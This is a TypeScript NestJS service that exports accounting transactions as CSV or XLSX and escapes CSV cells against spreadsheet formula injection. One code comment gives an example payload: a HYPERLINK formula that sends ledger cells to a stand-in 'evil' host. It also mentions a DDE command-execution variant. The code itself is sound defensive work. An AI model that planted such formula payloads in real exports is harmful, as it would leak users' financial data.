import { Injectable } from "@nestjs/common";
import { XlsxService } from "@common/xlsx/xlsx.service";
import { TransactionDirection, TransactionListRow } from "../dto/transaction.dto";

@Injectable()
export class TransactionsExportService {
  constructor(private readonly xlsx: XlsxService) {}

  /**
   * Build a CSV/XLSX buffer from the given list rows. XLSX path delegates to
   * the shared `XlsxService`; CSV is hand-rolled because we need a tiny,
   * dependency-free path for the most common export.
   */
  async exportRows(
    rows: TransactionListRow[],
    format: "csv" | "xlsx",
  ): Promise<{ buffer: Buffer; mimeType: string; filename: string }> {
    const formatted = rows.map((r) => ({
      Date: r.date,
      Libellé: r.label,
      "Recette/Dépense": r.direction === TransactionDirection.INCOME ? "Recette" : "Dépense",
      Mouvement: r.amount,
      Moyen: r.paymentMethod,
      "Pièce comptable": r.receiptReference ?? "",
      Vérif: r.verified ? "true" : "false",
      Solde: r.runningBalance,
      Remarques: r.remarks ?? "",
    }));

    if (format === "csv") {
      const headers = Object.keys(
        formatted[0] ?? {
          Date: "",
          Libellé: "",
          "Recette/Dépense": "",
          Mouvement: "",
          Moyen: "",
          "Pièce comptable": "",
          Vérif: "",
          Solde: "",
          Remarques: "",
        },
      );
      const lines = [headers.join(",")];
      for (const r of formatted) {
        lines.push(
          headers.map((h) => csvEscape(formatCell((r as Record<string, unknown>)[h]))).join(","),
        );
      }
      return {
        buffer: Buffer.from(lines.join("\n"), "utf-8"),
        mimeType: "text/csv; charset=utf-8",
        filename: "transactions.csv",
      };
    }

    return this.xlsx.buildSingleSheet(formatted, "Compta détaillée", "transactions.xlsx");
  }
}

/**
 * Characters Excel and LibreOffice treat as the start of a formula when opening
 * a .csv. A cell beginning with one of these is data to us and code to them.
 */
const FORMULA_LEADERS = /^[=+\-@\t\r]/;

/**
 * Quote for CSV, and neutralise spreadsheet formula injection.
 *
 * The `Libellé` column carries free text that a lower-privileged principal can
 * write: an A&C service account's income-declaration label is copied verbatim
 * into the ledger by the approval listener, and its DTO only validates
 * `@IsString() @MaxLength(200)`. Left unescaped, `=HYPERLINK("http://evil/?x="&SUM(E2:E999),"Cotisations")`
 * renders as an innocuous label in the treasurer's export and exfiltrates ledger
 * cells when clicked; the DDE variant can prompt for command execution.
 *
 * Prefixing with a single quote makes the spreadsheet treat the cell as text.
 * The value is unchanged in the file for any consumer that parses CSV properly.
 * The XLSX path needs no equivalent — `XLSX.utils.json_to_sheet` writes strings
 * as string cells, never as formulas.
 */
function csvEscape(value: string): string {
  const safe = FORMULA_LEADERS.test(value) ? `'${value}` : value;
  if (safe.includes(",") || safe.includes('"') || safe.includes("\n")) {
    return `"${safe.replace(/"/g, '""')}"`;
  }
  return safe;
}

function formatCell(value: unknown): string {
  if (value === null || value === undefined) return "";
  if (typeof value === "string") return value;
  if (typeof value === "number" || typeof value === "boolean" || typeof value === "bigint") {
    return String(value);
  }
  return "";
}
